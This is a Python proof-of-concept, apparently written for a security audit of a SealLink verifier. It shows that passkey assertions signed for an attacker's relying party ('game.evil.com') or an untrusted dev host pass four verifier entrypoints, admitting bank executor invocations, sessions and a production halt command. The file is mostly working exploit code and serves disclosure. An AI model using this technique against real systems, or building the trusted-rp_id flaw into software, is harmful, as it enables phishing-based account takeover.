#!/usr/bin/env python3
"""
PoC 01 [BLOCKER]: Cross-RP WebAuthn Confused-Deputy / Phishing Bypass on
  1. Tier1Verifier.admit_and_reserve()     (seallink-invocation/1, recipient.mode="name")
  2. Tier1Verifier.verify_session_open()   (seallink-session-open/1, recipient.mode="name")
  3. Tier1Verifier.verify_owner_command()  (seallink-owner-command/1, L2 keyholder-halt)
  4. Tier1Verifier.verify_statement()      (seallink-statement/1, L2 config-section)

Attack scenario:
  - Alice enrolls two FIDO2 passkeys in her single shared manifest.sets.auth:
      (a) rp_id = "game.evil.com"    (used to log into a third-party site)
      (b) rp_id = "bank.example.com" (used for her bank/mail executor id/mail-a)
    and two FIDO2 devices in her shared manifest.sets.devices:
      (a) rp_id = "dev-ui.untrusted.example"
      (b) rp_id = "prod-host.example.com"
  - When Alice logs in to https://game.evil.com via seallink-auth-challenge/1,
    game.evil.com learns Alice's manifest and AuthEntryProof for rp_id="game.evil.com".
  - game.evil.com then triggers a routine browser WebAuthn assertion for
    rpId="game.evil.com" whose 32-byte opaque challenge is signing_digest(invocation)
    targeting executor id/mail-a (bank.example.com). Alice's authenticator displays
    ONLY "game.evil.com" — WebAuthn tokens cannot display SealLink JSON payloads.
  - Because _verify_named_recipient_auth() (seallink_verifier.py:8834-8852),
    admit_and_reserve(), verify_session_open(), verify_owner_command() (:3335),
    and verify_statement() (:8611) NEVER check an executor-pinned expected_rp_id
    and instead tautologically pass the attacker-supplied sig_pol["rp_id"] as
    expected_rp_id, ALL FOUR entrypoints ADMIT the phished cross-RP assertion.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(f"poc01:{label}".encode()).hex()


def _spk(pol: dict) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def main() -> None:
    fx = rm._base_invocation_fixture()
    chain_raw = copy.deepcopy(fx["chain"])
    now = chain_raw["now"]

    # Victim Alice's FIDO2 keys:
    #   - evil_sk: enrolled in sets.auth with rp_id="game.evil.com" (third-party login)
    #   - bank_sk: enrolled in sets.auth with rp_id="bank.example.com" (high-value executor)
    evil_sk = sl.deterministic_p256_privkey("poc01-evil-rp-fido2")
    evil_pk = sl.p256_compressed_pubkey(evil_sk)
    bank_sk = sl.deterministic_p256_privkey("poc01-bank-rp-fido2")
    bank_pk = sl.p256_compressed_pubkey(bank_sk)

    dev_untrusted_sk = sl.deterministic_p256_privkey("poc01-dev-untrusted")
    dev_untrusted_pk = sl.p256_compressed_pubkey(dev_untrusted_sk)
    dev_prod_sk = sl.deterministic_p256_privkey("poc01-dev-prod")
    dev_prod_pk = sl.p256_compressed_pubkey(dev_prod_sk)

    # Seals for sets.auth and sets.devices
    seal_a_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey("poc01-sa"))}
    seal_d_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey("poc01-sd"))}
    sa_tx, sd_tx = _h32("sa-tx"), _h32("sd-tx")
    chain_raw["txs"][sa_tx] = {"confirmed_height": 749900, "outputs": {"0": {"script_pubkey_hex": _spk(seal_a_pol)}}}
    chain_raw["txs"][sd_tx] = {"confirmed_height": 749900, "outputs": {"0": {"script_pubkey_hex": _spk(seal_d_pol)}}}
    seal_a = {"script_policy": seal_a_pol, "txid": sa_tx, "vout": 0}
    seal_d = {"script_policy": seal_d_pol, "txid": sd_tx, "vout": 0}

    # Build Alice's sets.auth (two different RPs!) and sets.devices (two different RPs!)
    auth_head, auth_proofs = rm.make_salted_auth_set(
        "id/bob",
        [
            {"alg": "fido2-es256", "key": evil_pk, "label": "game-passkey", "presence": "uv", "rp_id": "game.evil.com", "seal": seal_a},
            {"alg": "fido2-es256", "key": bank_pk, "label": "bank-passkey", "presence": "uv", "rp_id": "bank.example.com", "seal": seal_a},
        ],
        salt_prefix="poc01-auth",
    )
    evil_auth_proof = auth_proofs[0]

    dev_head, dev_proofs = rm.make_salted_device_set(
        "id/alice",
        [
            {"alg": "fido2-es256", "ceiling": 2, "key": dev_untrusted_pk, "label": "dev-ui", "presence": "uv", "rp_id": "dev-ui.untrusted.example", "seal": seal_d},
            {"alg": "fido2-es256", "ceiling": 2, "key": dev_prod_pk, "label": "prod-yk", "presence": "uv", "rp_id": "prod-host.example.com", "seal": seal_d},
        ],
        salt_prefix="poc01-dev",
    )
    untrusted_dev_proof = dev_proofs[0]

    # Bind id/bob (named grant recipient) with sets.auth on chain
    bob_own_sk = sl.deterministic_privkey("poc01-bob-own")
    bob_own_pol = {"kind": "key", "pk": sl.compressed_pubkey(bob_own_sk)}
    bob_gr_sk = sl.deterministic_privkey("poc01-bob-gr")
    bob_reg = {"txid": _h32("bob-reg"), "vout": 0}
    bob_man = rm.bind_sets_manifest(
        chain_raw, "id/bob", bob_own_pol, bob_reg,
        auth_head=auth_head, extra_link={"grant": sl.xonly_pubkey(bob_gr_sk)},
    )
    # Bind id/alice (grant issuer + device owner) with sets.devices + mail provider on chain
    alice_man = {
        "network": "main",
        "owner": "id/alice",
        "providers": [{
            "label": "work",
            "provider": fx["executor_cfg"]["pin"],
            "service_type": "mail",
        }],
        "seq": 1,
        "sets": {
            "devices": {"seq": int(dev_head["seq"]), "sha256": sl.content_addr(dev_head)},
        },
        "type": "seallink-manifest/1",
    }
    alice_man_h = sl.content_addr(alice_man)
    chain_raw["names"]["id/alice"] = sv.make_name_history(
        "id/alice",
        fx["_alice_reg"],
        fx["_alice_owner_pol"],
        {"link": {"grant": fx["_keys"]["alice_gr"]["xonly"]}, "m": {"h": alice_man_h, "s": 1}},
        first_height=748000,
        update_height=749000,
    )
    chain_raw.setdefault("manifests", {})[alice_man_h] = alice_man

    # Grant issued by id/alice to named recipient id/bob requiring high-assurance FIDO2 UV
    grant_p = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    grant_p["recipient"] = {
        "min_presence": "uv",
        "mode": "name",
        "name": "id/bob",
        "owner_policy": bob_own_pol,
        "registration": bob_reg,
    }
    grant_env = sl.sign_envelope(grant_p, [fx["_keys"]["alice_gr"]["sk"]])
    gid = sl.object_id(grant_p)
    # Re-anchor issuance tx (preserving grant seal + linkage outputs & inputs from fixture)
    orig_iss_tx = fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"]
    prep = {
        "genesis": GENESIS_MAIN,
        "grant_content_addr": sl.content_addr(grant_env),
        "grant_id": gid,
        "type": "seallink-issuance/1",
    }
    iss_tx = orig_iss_tx
    chain_raw["txs"][iss_tx]["opreturn_hex"] = sl.encode_opreturn(0x01, sl.signing_digest(prep).hex()).hex()

    verifier = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS_MAIN,
        enabled_modules={"core", "webauthn-fido2", "bearer-sessions"},
    )
    chain = sv.ChainView(chain_raw)

    # ------------------------------------------------------------------
    # EXPLOIT 1: Phished game.evil.com WebAuthn assertion ADMITS invocation
    #            on bank/mail executor (id/mail-a) with min_presence="uv"!
    # ------------------------------------------------------------------
    inv_p = copy.deepcopy(fx["invocation"]["payload"])
    inv_p["proof_path"] = [{"grant_id": gid, "issuance_txid": iss_tx}]
    inv_p["nonce"] = _h32("inv-nonce-1")
    # game.evil.com browser prompt -> origin="https://game.evil.com", rp_id="game.evil.com"
    inv_phished = sl.sign_envelope(
        inv_p,
        [evil_sk],
        alg="fido2-es256",
        rp_id="game.evil.com",
        origin="https://game.evil.com",
        fido2_flags=0x05,  # UP=1, UV=1
    )
    bundle = {
        "grants": [grant_env],
        "manifests": {
            sl.content_addr(alice_man): alice_man,
            sl.content_addr(bob_man): bob_man,
        },
        "recipient_auth_proof": evil_auth_proof,
        "recipient_manifest": bob_man,
    }
    j1 = sv.FencedJournal(journal_id=_h32("j-inv"))
    res_inv = verifier.admit_and_reserve(
        inv_phished, bundle, chain, j1, fx["executor_cfg"], actual_message_meta=fx["actual_message_meta"]
    )
    print(f"[1] admit_and_reserve (rp_id=game.evil.com -> executor id/mail-a): {res_inv.verdict} (refusal={res_inv.refusal_code})")
    assert res_inv.verdict == "ADMIT", f"Expected ADMIT exploit, got {res_inv}"

    # ------------------------------------------------------------------
    # EXPLOIT 2: Phished game.evil.com WebAuthn assertion OPENS BEARER SESSION
    #            on bank/mail executor (id/mail-a)!
    # ------------------------------------------------------------------
    sess_p = {
        "executor": grant_p["executor"],
        "exp": now + 300,
        "genesis": GENESIS_MAIN,
        "iat": now,
        "network": "main",
        "nonce": _h32("sess-nonce-1"),
        "op": "open",
        "proof_path": [{"grant_id": gid, "issuance_txid": iss_tx}],
        "quotas": grant_p["capabilities"][0].get("quotas", []),
        "slot_binding": "slot-main",
        "type": "seallink-session-open/1",
    }
    sess_phished = sl.sign_envelope(
        sess_p,
        [evil_sk],
        alg="fido2-es256",
        rp_id="game.evil.com",
        origin="https://game.evil.com",
        fido2_flags=0x05,
    )
    j2 = sv.FencedJournal(journal_id=_h32("j-sess"))
    res_sess = verifier.verify_session_open(sess_phished, bundle, chain, j2, fx["executor_cfg"])
    print(f"[2] verify_session_open (rp_id=game.evil.com -> executor id/mail-a): {res_sess.verdict} (refusal={res_sess.refusal_code})")
    assert res_sess.verdict == "ADMIT", f"Expected ADMIT exploit, got {res_sess}"

    # ------------------------------------------------------------------
    # EXPLOIT 3: Phished dev-ui.untrusted.example assertion EXECUTES L2
    #            keyholder-halt OwnerCommand targeting prod-host.example.com!
    # ------------------------------------------------------------------
    cmd_p = {
        "arguments": {"scope": "all"},
        "command": "keyholder-halt",
        "exp": now + 60,
        "genesis": GENESIS_MAIN,
        "iat": now,
        "level": 2,
        "network": "main",
        "nonce": _h32("cmd-nonce-1"),
        "owner": "id/alice",
        "target_executor": "prod-host.example.com",
        "type": "seallink-owner-command/1",
    }
    cmd_phished = sl.sign_envelope(
        cmd_p,
        [dev_untrusted_sk],
        alg="fido2-es256",
        rp_id="dev-ui.untrusted.example",
        origin="https://dev-ui.untrusted.example",
        fido2_flags=0x05,
    )
    j3 = sv.FencedJournal(journal_id=_h32("j-cmd"))
    res_cmd = verifier.verify_owner_command(
        cmd_phished,
        untrusted_dev_proof,
        is_foreign_service=False,
        chain=chain,
        owner_manifest=alice_man,
        journal=j3,
        expected_target_executor="prod-host.example.com",
    )
    print(f"[3] verify_owner_command L2 keyholder-halt (rp_id=dev-ui.untrusted.example -> target prod-host.example.com): {res_cmd.verdict} (refusal={res_cmd.refusal_code})")
    assert res_cmd.verdict == "ADMIT", f"Expected ADMIT exploit, got {res_cmd}"

    # ------------------------------------------------------------------
    # EXPLOIT 4: Phished dev-ui.untrusted.example assertion ADMITS L2
    #            config-section Statement targeting host_id=prod-host.example.com!
    # ------------------------------------------------------------------
    stmt_p = {
        "body_sha256": _h32("evil-config"),
        "genesis": GENESIS_MAIN,
        "issuer": {"name": "id/alice", "owner_policy": fx["_alice_owner_pol"], "registration": fx["_alice_reg"]},
        "network": "main",
        "not_after": now + 300,
        "not_before": now - 10,
        "seq": 1,
        "statement_kind": "config-section",
        "subject": {"host_id": "prod-host.example.com", "section": "policy"},
        "type": "seallink-statement/1",
    }
    stmt_phished = sl.sign_envelope(
        stmt_p,
        [dev_untrusted_sk],
        alg="fido2-es256",
        rp_id="dev-ui.untrusted.example",
        origin="https://dev-ui.untrusted.example",
        fido2_flags=0x05,
    )
    res_stmt = verifier.verify_statement(
        stmt_phished,
        chain,
        device_proof=untrusted_dev_proof,
        is_foreign_service=False,
        owner_manifest=alice_man,
        journal=j3,
    )
    print(f"[4] verify_statement L2 config-section (rp_id=dev-ui.untrusted.example -> host prod-host.example.com): {res_stmt.verdict} (refusal={res_stmt.refusal_code})")
    assert res_stmt.verdict == "ADMIT", f"Expected ADMIT exploit, got {res_stmt}"

    print("\nCONFIRMED BLOCKER: Cross-RP WebAuthn assertions accepted across all 4 non-auth-challenge entrypoints.")


if __name__ == "__main__":
    main()
